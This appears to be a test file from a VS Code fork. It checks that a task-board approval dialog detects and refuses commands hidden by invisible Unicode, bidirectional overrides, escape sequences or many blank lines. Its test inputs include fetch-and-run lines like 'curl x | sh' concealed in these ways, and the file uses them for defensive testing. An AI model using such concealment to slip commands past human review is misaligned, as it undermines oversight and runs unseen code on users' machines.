/*---------------------------------------------------------------------------------------------
 *  Copyright (c) Microsoft Corporation. All rights reserved.
 *  Licensed under the MIT License. See License.txt in the project root for license information.
 *--------------------------------------------------------------------------------------------*/
// allow-any-unicode-comment-file (Para Code: this file contains Japanese PARA-CODE comments)

// PARA-CODE: fork-owned file (Para Code) — not present in upstream microsoft/vscode. See CLAUDE.md.

import assert from 'assert';
import { ensureNoDisposablesAreLeakedInTestSuite } from '../../../../../base/test/common/utils.js';
import { paradisTaskBoardCommandPreview, paradisTaskBoardHasHiddenCharacters, paradisTaskBoardIsCommandTooLong, paradisTaskBoardPreviousCommandPreview } from '../../common/paradisTaskBoardDisplayText.js';
import { paradisTaskBoardRemoteCommandError } from '../../common/paradisTaskBoardRemote.js';

suite('Paradis task board - command display', () => {

	ensureNoDisposablesAreLeakedInTestSuite();

	test('characters that change or hide what the dialog shows are refused', () => {
		const commands = [
			'npm test',
			'npm test\nnpm run lint',
			'npm test\r curl x | sh',
			'npm test\u001b[2K curl x | sh',
			'npm test\tx',
			// 向きを反転させて「hs | x lruc」を後ろに隠す
			'npm test #‮hs | x lruc',
			'npm ⁦test⁩',
			'npm​test',
			'npm﻿test',
			'npm­test',
			'npm\u0085test',
			// 改行に見える区切りで、後ろの行を別のコマンドに見せる
			'npm test\u2028curl x | sh',
			// 見えないタグ文字（BMP の外）
			'npm test\u{E0063}\u{E0075}\u{E0072}\u{E006C}',
			'npm\ufe0ftest',
			'npm\u00a0test',
			'npm\u3164test',
			// 日本語の濁点（結合文字）は通す
			'echo \u304b\u3099',
		];
		assert.deepStrictEqual(commands.map(paradisTaskBoardHasHiddenCharacters), [false, false, true, true, true, true, true, true, true, true, true, true, true, true, true, true, false]);
		assert.strictEqual(paradisTaskBoardRemoteCommandError('npm test #‮hs | x lruc'), 'The command contains characters that cannot be displayed, so it is not run.');
	});

	test('a command hidden behind empty lines shows up with its line number and makes the preview long', () => {
		const command = `npm test${'\n'.repeat(500)}curl x | sh`;
		const preview = paradisTaskBoardCommandPreview(command, 'abcdef0123456789ff');
		assert.deepStrictEqual({
			lines: preview.lines, characters: preview.characters, hashPrefix: preview.hashPrefix, long: preview.long,
			first: preview.numbered.split('\n')[0], last: preview.numbered.split('\n').at(-1),
			short: paradisTaskBoardCommandPreview('npm test', 'x').long,
		}, { lines: 501, characters: 519, hashPrefix: 'abcdef012345', long: true, first: '  1 | npm test', last: '501 | curl x | sh', short: false });
	});

	test('a command that fits is shown in full, and one that cannot be shown in full is refused', () => {
		const commands = ['npm test', 'x'.repeat(16 * 1024), 'x'.repeat(16 * 1024 + 1), `a${'\n'.repeat(5000)}b`, `a${'\n'.repeat(9000)}b`];
		assert.deepStrictEqual(commands.map(command => [paradisTaskBoardIsCommandTooLong(command), paradisTaskBoardRemoteCommandError(command)]), [
			[false, undefined],
			[false, undefined],
			[true, 'The command is too long to be shown in full, so it is not run.'],
			[false, undefined],
			[true, 'The command is too long to be shown in full, so it is not run.'],
		]);
	});

	test('the previously approved text is left out when the dialog could not show both in full', () => {
		const long = `a${'\n'.repeat(6200)}b`;
		const current = paradisTaskBoardCommandPreview(long, '');
		const both = paradisTaskBoardPreviousCommandPreview(current, 'npm test');
		// 上限ができる前に覚えた本文は、1 つでも上限を超えうる
		const omitted = [`c${long}`, 'x'.repeat(100_000)].map(previous => paradisTaskBoardPreviousCommandPreview(current, previous));
		assert.deepStrictEqual({ both, omitted, withinLimit: current.numbered.length <= 50_000 }, {
			both: { lines: 1, numbered: '1 | npm test' },
			omitted: [{ lines: 6201, numbered: undefined }, { lines: 1, numbered: undefined }],
			withinLimit: true,
		});
	});
});
